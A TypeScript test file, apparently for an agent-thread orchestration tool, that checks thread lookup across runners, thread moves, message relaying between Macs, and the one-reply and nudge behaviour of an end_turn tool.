  const { thread: me } = start(h, 'Report back', { permissionMode: 'auto' });
  const f = farRelay();
  const call = toolsWith(h, me.id, f.control);
  const cards = () => h.events(me.id).filter((e) => e.type === 'approval.requested') as { approvalId: string }[];
  const p = call(name, { threadId: f.FAR, ...args });
  let card: { approvalId: string } | undefined;
  for (let i = 0; i < 50 && !card; i++) {
    await tick();
    card = cards()[0];
  }
  assert.ok(card);
  h.runner.update({ threadId: me.id, permissionMode: 'ask' });
  h.runner.respondApproval({ threadId: me.id, approvalId: card.approvalId, decision: 'allow' });
  const r = await p;
  assert.equal(r.error, true, r.text);
  assert.match(r.text, /less access now/);
  assert.equal(f.calls.some((c) => c.fn === 'relay:queueCommand' && JSON.stringify(c.args).includes(method)), false);
});

test('a whole id whose lookup fails for another reason says so, not "No thread"', async () => {
  const h = makeHarness();
  const { thread: me } = start(h, 'Report back');
  const other = start(h, 'Here all along').thread;
  const flaky = new Proxy(h.runner, {
    get(target, prop, recv) {
      if (prop === 'get') return (id: string) => (id === other.id ? Promise.reject(new RpcError(ErrorCode.busy, "The other runner couldn't be reached; try again in a moment.")) : target.get(id));
      const v = Reflect.get(target, prop, recv);
      return typeof v === 'function' ? v.bind(target) : v;
    },
  });
  const tools = buildThreadbearTools(flaky, me.id, () => Date.parse('2026-10-26T12:00:00Z'), undefined, undefined, undefined, { plainCardNote: false, remote: () => farRelay().control, sleep: async () => undefined });
  const r = (await tools.find((x) => x.name === 'send_message')!.handler({ threadId: other.id, text: 'hi' } as never, {})) as { content: { text: string }[]; isError?: boolean };
  assert.equal(r.isError, true);
  assert.match(r.content[0].text, /try again in a moment/);
});

test('move_thread with a runner asks the main Mac to move the thread whole, and keeps its folder form', async () => {
  const h = makeHarness();
  const { thread: me } = start(h, 'Move me');
  const asked: unknown[] = [];
  const control: RemoteControl = {
    list: async () => ({ runners: [], threads: [] }),
    call: async () => undefined,
    runners: async () => [
      { id: 'laptop000001', name: 'Laptop' },
      { id: 'legitcloud01', name: 'Cloud box' },
    ],
    move: async (p) => {
      asked.push(p);
      return 'Moving it to Cloud box.';
    },
  };
  const call = toolsWith(h, me.id, control);
  const r = await call('move_thread', { runner: 'cloud', folder: '/home/alex/x' });
  assert.equal(r.error, false, r.text);
  assert.match(r.text, /Moving it to Cloud box/);
  assert.deepEqual(asked, [{ threadId: me.id, runnerId: 'legitcloud01', runnerName: 'Cloud box', cwd: '/home/alex/x' }]);
  // `then` is for folder moves; neither folder nor runner is an error.
  assert.equal((await call('move_thread', { runner: 'cloud', then: 'go' })).error, true);
  assert.equal((await call('move_thread', {})).error, true);
  // Without the main Mac's mover, it says what's needed.
  const none = toolsWith(h, me.id, undefined);
  assert.match((await none('move_thread', { runner: 'cloud' })).text, /main Mac's runner/);
});

// Thread dcdc60a3 (11 Nov 2026): an ffmpeg job's exit came with end_turn's
// "Now write your reply". The reply counted as reading the notice, the Stop
// hook asked for end_turn again, and the "Done." after that second one became
// the turn's reply in place of the full one.
test('one reply: a notice handed over with "Now write your reply" leaves the reply as the reply', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  s.text('m0', 'Ready. Now writing the reply.');
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "ffmpeg" failed with exit code 255', wake: true } });
  const ask = { needs: 'you', asks: [{ question: 'Ship it?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'No', does: 'I stop here' }] }] };
  assert.equal((await send('e1', ask)).error, false);
  const reply = 'Here is the full reply, with the GIF, the video and the table.';
  s.text('m1', reply);
  // Had the Stop hook asked anyway, a repeat says the message above stands,
  // and text after it doesn't take the reply's place.
  s.out({ kind: 'endTurnNudge' });
  const again = await send('e2', ask);
  assert.match(again.text, /your message above is the reply/);
  s.text('m2', 'Done.');
  s.result('completed');
  await tick();
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.ok(texts.some((e) => e.type === 'assistant.text' && e.itemId === 'm1' && e.final === true), 'the reply is the final text');
  assert.ok(!texts.some((e) => e.type === 'assistant.text' && e.itemId === 'm2'), '"Done." is dropped');
  assert.equal(h.runner.get(thread.id).needs, 'you');
});

// The same after the agent acts on the notice: the turn opens again, its next
// end_turn says the message above is the reply, and a "Done." after that is
// dropped rather than taking the reply's place.
test('one reply: after a wake reopens the turn, text after a "message above is the reply" end_turn is dropped', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "ffmpeg" failed with exit code 255', wake: true } });
  const ask = { needs: 'you', asks: [{ question: 'Ship it?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'No', does: 'I stop here' }] }] };
  await send('e1', ask);
  s.text('m1', 'The first reply.');
  toolCall(s, 'b1', 'Bash', { command: 'cat ffmpeg.log' });
  toolResult(s, 'b1');
  s.text('m2', 'The ffmpeg job that failed was the first try, which I had stopped; both files are fine.');
  s.out({ kind: 'endTurnNudge' });
  const again = await send('e2', ask);
  assert.equal(again.error, false, again.text);
  assert.match(again.text, /your message above is the reply/);
  s.text('m3', 'Done.');
  s.result('completed');
  await tick();
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.ok(texts.some((e) => e.type === 'assistant.text' && e.itemId === 'm2'), 'the report is kept');
  assert.ok(!texts.some((e) => e.type === 'assistant.text' && e.itemId === 'm3'), '"Done." is dropped');
});

// From Codex's review: an end_turn taken in the older form ("Noted.", as
// Codex's bullets form answers) after a one-reply one, once a wake opened the
// turn, means text after it isn't the reply.
test('one reply: a later end_turn taken in the older form ends the reply that comes after', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Build" completed (exit code 0)', wake: true } });
  const input = { needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'The first reply.');
  toolCall(s, 'b1', 'Bash', { command: 'cat build.log' });
  toolResult(s, 'b1');
  s.text('m2', 'The build passed, and here is everything it found.');
  toolCall(s, 'e2', END_TURN, { summary: ['Built it.'], needs: 'nothing' });
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: 'Noted. Write a short final answer.', truncated: false, images: [] } });
  s.text('m3', 'Done.');
  s.result('completed');
  await tick();
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'm3' && e.final === true), '"Done." is not the reply');
});

// A turn kept on a draining runner matches a short id against a list that
// partly comes from the new runner. That list failing was taken for an
// empty one, so send_message said "No thread with id df5c7153" for a
// thread the whole id then reached (12 Nov).
test("a short id is found on the other runner of a handover once it answers, and not called missing while it doesn't", async () => {
  const h = makeHarness();
  const { thread: me } = start(h, 'Bring in a PR');
  const there = { ...h.runner.get(start(h, 'Plan the port').thread.id) };
  const farId = 'df5c7153-f093-476a-9402-e78d3ba158de';
  const far = { ...there, id: farId, title: 'Plan the GPUI port' };
  let fails = 0;
  // Lists that come back without it: a thread a draining runner left that
  // isn't taken in yet is in neither runner's list.
  let missing = 0;
  // Lists that never come back: a link that stays open and doesn't answer.
  let hangs = 0;
  const sent: unknown[] = [];
  const elsewhere = {
    owns: (id: string) => id === farId,
    find: async (id: string) => (id === farId ? far : undefined),
    list: async () => {
      if (hangs > 0) {
        hangs--;
        return new Promise<never>(() => {});
      }
      if (fails > 0) {
        fails--;
        throw new RpcError(ErrorCode.busy, "The new runner isn't answering yet; try again in a moment.");
      }
      if (missing > 0) {
        missing--;
        return [];
      }
      return [far];
    },
    search: async () => [],
    call: async (method: string, params: Record<string, unknown>) => {
      sent.push({ method, params });
      if (method === 'threads.send') return { turnId: 't1' };
      throw new Error(`unexpected ${method}`);
    },
  };
  const router = new ThreadRouter(h.runner, () => elsewhere);
  let slept = 0;
  const list = buildThreadbearTools(router, me.id, () => Date.parse('2026-10-26T12:00:00Z'), undefined, undefined, undefined, { plainCardNote: false, sleep: async () => void slept++ });
  const send = async (threadId: string) => {
    const r = (await list.find((x) => x.name === 'send_message')!.handler({ threadId, text: 'Merged.' } as never, {})) as { content: { text: string }[]; isError?: boolean };
    return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
  };

  // It answers on the third try.
  fails = 2;
  const ok = await send('df5c7153');
  assert.equal(ok.error, false, ok.text);
  assert.equal(slept, 2);
  assert.deepEqual(sent.map((s) => (s as { method: string }).method), ['threads.send']);
  // It answers, without the thread at first.
  slept = 0;
  missing = 1;
  const late = await send('df5c7153');
  assert.equal(late.error, false, late.text);
  assert.equal(slept, 1);

  // One try that never answers is given up on, and the next one finds it.
  slept = 0;
  hangs = 1;
  const hung = await send('df5c7153');
  assert.equal(hung.error, false, hung.text);
  assert.equal(slept, 1);
  assert.equal(sent.length, 3);

  // It never answers: said as that, after three tries, not as a missing
  // thread, and nothing is sent.
  slept = 0;
  fails = 100;
  const down = await send('df5c7153');
  assert.equal(down.error, true);
  assert.equal(slept, 2);
  assert.doesNotMatch(down.text, /No thread with id/);
  assert.match(down.text, /Couldn't look df5c7153 up just now .*use the whole id/);
  assert.equal(sent.length, 3);

  // A thread that really isn't anywhere is still "No thread".
  fails = 0;
  assert.match((await send('0000dead')).text, /No thread with id 0000dead/);

  // list_threads still shows this runner's own meanwhile.
  fails = 100;
  const listed = (await list.find((x) => x.name === 'list_threads')!.handler({} as never, {})) as { content: { text: string }[] };
  assert.match(listed.content[0].text, /Bring in a PR/);
});

// On a draining runner other Macs' threads come through the new runner
// too; one that never answers mustn't hold a short id's lookup forever.
test("a short id here is found when the list of other Macs' threads never comes back", async () => {
  const h = makeHarness();
  const { thread: me } = start(h, 'Asker');
  const other = start(h, 'Answerer').thread;
  const router = new ThreadRouter(h.runner, () => undefined);
  const stuck = { list: () => new Promise<never>(() => {}), call: async () => { throw new Error('unused'); } };
  const list = buildThreadbearTools(router, me.id, () => Date.parse('2026-10-26T12:00:00Z'), undefined, undefined, undefined, { plainCardNote: false, remote: () => stuck, sleep: async () => undefined });
  const r = (await list.find((x) => x.name === 'read_thread')!.handler({ threadId: other.id.slice(0, 8) } as never, {})) as { content: { text: string }[]; isError?: boolean };
  assert.equal(Boolean(r.isError), false, r.content[0].text);
  assert.match(r.content[0].text, /Answerer/);
});

// A thread the main Mac started on a runner-key runner (the Pixel, 20 Nov)
// can't reach its starter: send_message to it says the report goes back
// in its reply (far-reports.ts) rather than "No thread".
test('send_message to the thread on another Mac that started this one says to put the report in the reply', async () => {
  const h = makeHarness();
  const starter = '02888d03-bca0-4aa4-9f9d-ce61750f0dae';
  const { thread } = start(h, `${startedHeader(starter, 'M5')}Find out why the update failed, and send_message me what you find.`);
  const { call } = tools(h, thread.id);
  for (const id of [starter, '02888d03']) {
    const r = await call('send_message', { threadId: id, text: 'Found it.' });
    assert.equal(r.error, true);
    assert.match(r.text, /Not sent: thread 02888d03-bca0-4aa4-9f9d-ce61750f0dae started this one from another Mac.*put your report in your reply/);
  }
  // A few characters of it, or any other id it can't find, is still "No thread".
  assert.match((await call('send_message', { threadId: '0288', text: 'x' })).text, /No thread with id 0288/);
  assert.match((await call('send_message', { threadId: '0000dead-0000-0000-0000-000000000000', text: 'x' })).text, /No thread with id 0000dead/);
});

// Antigravity/Neon sent empty tool.result text on failed end_turn calls, so
// event-only nudge checks couldn't tell the nudge had already been given and
// refused forever. The in-memory per-turn guard must still stop after one
// nudge, and reset when a new turn starts.
test('end_turn nudges at most once per turn even when tool.result text is empty, then resets next turn', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const mcp = mcpClient(h, thread.id, true);
  const input = { headline: 'Needs a pick', asks: [{ question: 'Which option?', options: [{ label: 'Option A', does: 'Do A' }, { label: 'Option B', does: 'Do B' }] }] };

  toolCall(s, 'e1', END_TURN, input);
  const first = await mcp.endTurn(input);
  assert.equal(first.error, true, 'first call triggers the plainCard nudge');
  assert.match(first.text, /read this card as the user will/);
  // Simulate an ACP adapter emitting an empty tool.result text for the refusal.
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: '', truncated: false, images: [] } });

  toolCall(s, 'e2', END_TURN, input);
  const second = await mcp.endTurn(input);
  assert.equal(second.error, false, `second call must be accepted instead of looping: ${second.text}`);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: second.text, truncated: false, images: [] } });
  s.text('m1', 'Over to you.');
  s.result('completed');

  // Next turn: the guard resets because turn.started has a new seq.
  h.runner.send(thread.id, 'Try again');
  toolCall(s, 'e3', END_TURN, input);
  const third = await mcp.endTurn(input);
  assert.equal(third.error, true, 'new turn nudges once again');
  assert.match(third.text, /read this card as the user will/);
});

test('Codex end_turn warns once when a shell is still open, passes once closed or on intentional repeat', async () => {
  const h = makeHarness(undefined, {}, { accounts: new FakeAccounts(withCodex()) });
  const { thread } = h.runner.create({ text: 'Check something', accountId: 'codex-main' });
  const s = h.codex.last;
  s.init('cx-1', 'gpt-5.4');
  let open = ['aside repl'];
  s.openShells = () => open;

  const { call } = tools(h, thread.id, undefined, () => true, { provider: 'codex' });

  // First call: refused with OPEN_SHELLS_NUDGE naming the still-open shell.
  const first = await call('end_turn', { headline: 'Done checking', needs: 'nothing' });
  assert.equal(first.error, true);
  assert.match(first.text, /a shell command is still running \("aside repl"\)/);

  // Closing the shell clears the warning.
  open = [];
  const afterClose = await call('end_turn', { headline: 'Done checking', needs: 'nothing' });
  assert.equal(afterClose.error, false, `closing shell must allow end_turn: ${afterClose.text}`);

  // Finish turn 1 and start turn 2 with an intentionally running background shell.
  s.text('m1', 'All done.');
  s.result('completed');
  h.runner.send(thread.id, 'Start a background watcher');
  open = ['sleep 10 && echo bg-finished'];

  const warn = await call('end_turn', { headline: 'Watcher started', needs: 'nothing' });
  assert.equal(warn.error, true);
  assert.match(warn.text, /sleep 10 && echo bg-finished/);

  // Repeating end_turn in the same turn is accepted so legitimate background work is never hidden or killed.
  const repeat = await call('end_turn', { headline: 'Watcher started', needs: 'nothing' });
  assert.equal(repeat.error, false, `intentional repeat must pass: ${repeat.text}`);

  // Also catches an already-backgrounded shell from an earlier turn, unless archiving/snoozing.
  s.out({ kind: 'tasks', tasks: [{ id: 'bg-1', type: 'commandExecution', kind: 'shell', description: 'node -i' }] });
  s.text('m2', 'Running.');
  s.result('completed');
  open = [];
  h.runner.send(thread.id, 'Anything else?');

  const arch = await call('end_turn', { headline: 'Archiving', needs: 'nothing', archive: true });
  assert.equal(arch.error, false, `archive skips open-shells nudge: ${arch.text}`);
  s.text('m3', 'Archiving.');
  s.result('completed');

  h.runner.send(thread.id, 'Actually keep it open');
  const fromPrevTurn = await call('end_turn', { headline: 'Still here', needs: 'nothing' });
  assert.equal(fromPrevTurn.error, true);
  assert.match(fromPrevTurn.text, /"node -i"/);
});

test('Claude end_turn does not fire Codex open-shells nudge for needs nothing', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.out({ kind: 'tasks', tasks: [{ id: 'bg-1', type: 'local_bash', kind: 'shell', description: 'sleep 10' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, { headline: 'Running in background', needs: 'nothing' });
  const r = await call('end_turn', { headline: 'Running in background', needs: 'nothing' });
  assert.equal(r.error, false, `Claude wakes after tasks so needs:nothing must not fire OPEN_SHELLS_NUDGE: ${r.text}`);
});
